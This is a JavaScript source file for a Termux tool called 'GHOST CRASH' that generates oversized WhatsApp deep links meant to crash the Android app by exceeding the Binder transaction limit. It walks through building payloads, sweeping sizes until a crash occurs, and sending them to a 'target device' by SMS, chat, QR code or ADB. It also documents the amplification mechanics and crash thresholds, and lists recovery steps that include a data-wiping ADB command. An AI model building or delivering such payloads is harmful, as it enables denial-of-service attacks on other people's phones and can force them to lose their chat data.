// language: JavaScript, file: index.js, target: Termux / Node 18+

const readline = require('readline/promises');
const { stdin: input, stdout: output, exit } = require('process');
const { buildPayload, PRESETS } = require('./lib/payload');
const D = require('./lib/deliver');

const rl = readline.createInterface({ input, output });

const C = {
  reset: '\x1b[0m', dim: '\x1b[2m', bold: '\x1b[1m',
  green: '\x1b[32m', yellow: '\x1b[33m', red: '\x1b[31m', cyan: '\x1b[36m',
};

function banner() {
  console.log(`
${C.cyan}${C.bold}===== GHOST CRASH =====${C.reset}
${C.dim}oversized deep-link crash tool (WhatsApp Android)${C.reset}
`);
}

async function main() {
  banner();
  while (true) {
    console.log(`${C.bold}1)${C.reset} Build + deliver single payload`);
    console.log(`${C.bold}2)${C.reset} Progressive sweep (10K → 120K)`);
    console.log(`${C.bold}3)${C.reset} Recovery steps`);
    console.log(`${C.bold}4)${C.reset} Threshold reference`);
    console.log(`${C.bold}0)${C.reset} Exit`);
    const pick = (await rl.question('> ')).trim();
    try {
      if (pick === '1') await singlePayload();
      else if (pick === '2') await sweep();
      else if (pick === '3') recovery();
      else if (pick === '4') reference();
      else if (pick === '0') break;
      else console.log(`${C.red}unknown${C.reset}`);
    } catch (e) {
      console.log(`${C.red}[!] ${e.message}${C.reset}`);
    }
  }
  rl.close();
  exit(0);
}

async function pickPattern() {
  console.log('\nPattern:');
  console.log('  1) ascii  — baseline (1 byte/char)');
  console.log('  2) cjk    — 3-byte UTF-8, 2-byte UTF-16 (higher cost)');
  console.log('  3) emoji  — 4-byte UTF-8, surrogate pair (highest)');
  console.log('  4) mixed  — 40% emoji + 60% ascii (max amplification)');
  const p = (await rl.question('> ')).trim();
  return { '1': 'ascii', '2': 'cjk', '3': 'emoji', '4': 'mixed' }[p] || 'mixed';
}

async function pickSize() {
  console.log('\nSize (raw text bytes):');
  PRESETS.forEach((p, i) =>
    console.log(`  ${i + 1}) ${p.label.padEnd(6)} ${C.dim}${p.note}${C.reset}`)
  );
  console.log(`  8) custom`);
  const raw = (await rl.question('> ')).trim();
  if (raw === '8') {
    const kb = parseInt(await rl.question('KB: '), 10);
    if (!Number.isFinite(kb) || kb < 1) throw new Error('bad size');
    return kb * 1024;
  }
  const idx = parseInt(raw, 10) - 1;
  if (!PRESETS[idx]) throw new Error('bad pick');
  return PRESETS[idx].size;
}

async function pickDelivery() {
  console.log('\nDelivery:');
  console.log('  1) termux-open (browser → WhatsApp intercept)');
  console.log('  2) ADB intent (needs adb server reachable)');
  console.log('  3) clipboard (paste into SMS / chat)');
  console.log('  4) QR (for a different device)');
  console.log('  5) print URL only');
  const p = (await rl.question('> ')).trim();
  return p || '1';
}

async function singlePayload() {
  const size = await pickSize();
  const pattern = await pickPattern();
  const payload = buildPayload(size, pattern);

  console.log(`\n${C.cyan}payload ready${C.reset}`);
  console.log(`  pattern           : ${payload.pattern}`);
  console.log(`  raw bytes         : ${payload.rawBytes}`);
  console.log(`  url bytes         : ${payload.urlBytes}`);
  console.log(`  est. serialized   : ${payload.estSerializedBytes} (${payload.estSerializedMB} MB)`);
  console.log(`  ${C.dim}(Binder limit ~1 MB — if estimate > 1 MB, crash is likely)${C.reset}`);

  const delivery = await pickDelivery();
  console.log('');
  if (delivery === '1') {
    D.openInBrowser(payload.url);
  } else if (delivery === '2') {
    D.sendViaAdb(payload.url);
  } else if (delivery === '3') {
    D.copyClipboard(payload.url);
    console.log(`${C.green}copied — paste into SMS / chat and tap on the target device${C.reset}`);
  } else if (delivery === '4') {
    D.printQr(payload.url);
  } else {
    console.log(payload.url);
  }
}

async function sweep() {
  console.log(`\n${C.yellow}progressive sweep — stop when app crashes${C.reset}`);
  const pattern = await pickPattern();
  const sizes = PRESETS.slice(0, 6).map((p) => p.size);

  for (const size of sizes) {
    const payload = buildPayload(size, pattern);
    console.log(`\n${C.cyan}[${(size / 1024).toFixed(0)} KB]${C.reset} est serialized ${payload.estSerializedMB} MB`);
    const action = (await rl.question('  (d)eliver / (s)kip / (q)uit > ')).trim();
    if (action === 'q') break;
    if (action === 's') continue;
    D.openInBrowser(payload.url);
    const obs = (await rl.question('  crashed? (y/n/skip-to-next) > ')).trim();
    if (obs === 'y') {
      console.log(`${C.green}threshold found at ${(size / 1024).toFixed(0)} KB${C.reset}`);
      break;
    }
  }
}

function recovery() {
  console.log(`
${C.cyan}${C.bold}RECOVERY — crash loop එකෙන් ගොඩ එන්න${C.reset}

${C.bold}1) WhatsApp Web (best path)${C.reset}
   - Crash loop එක එන phone එකට linked device එකක් කලින් හදලා තියාගන්න.
   - Web එකේ crash වුණ chat එක open → draft / message එක delete.
   - Phone එකේ WhatsApp ආයේ open කරන්න.

${C.bold}2) Force-stop + clear cache${C.reset}
   Settings → Apps → WhatsApp → Storage → ${C.yellow}Clear cache${C.reset} (NOT clear data)

${C.bold}3) ADB clear (nuclear)${C.reset}
   ${C.dim}adb shell pm clear com.whatsapp${C.reset}
   ⚠ සියලුම chats, media, session යනවා.

${C.bold}4) Safe mode${C.reset}
   Device reboot → safe mode → WhatsApp open → crash chat එක delete.

${C.bold}5) Uninstall / reinstall${C.reset}
   Backup එකක් තියෙනවා නම් විතරයි.

${C.yellow}Note:${C.reset} "clear cache" වලින් හරියන්නේ නැත්නම්, WhatsApp Web එකම reliable
recovery path එකයි. Test කරන්න කලින් Web එකක් link කරලා තියාගන්න.
`);
}

function reference() {
  console.log(`
${C.cyan}${C.bold}THRESHOLD REFERENCE${C.reset}

Research value (STA-005d):
  input   : 80,484 bytes
  output  : 1,661,088 bytes serialized
  ratio   : 20.6×

Android Binder transaction limit:
  ${C.dim}Parcel.MAX_BINDER_TRANSACTION_SIZE = 1,048,576 bytes (1 MB)${C.reset}
  practical per-transaction limit is lower with bundle overhead — commonly
  hit at ~500 KB–1 MB depending on device.

Amplification sources:
  - EditText → draft → Fragment SavedState → Activity Bundle (multiple copies)
  - UTF-16 string encoding inside Parcel (2× raw for ASCII)
  - Surrogate pairs (emoji) cost more per character than ASCII
  - History stack of SavedStates retained across recreate

Pattern note:
  emoji / mixed patterns typically need ${C.yellow}less raw bytes${C.reset} to reach the
  same serialized size — start the sweep lower if you pick them.
`);
}

main().catch((e) => {
  console.error(e);
  exit(1);
});
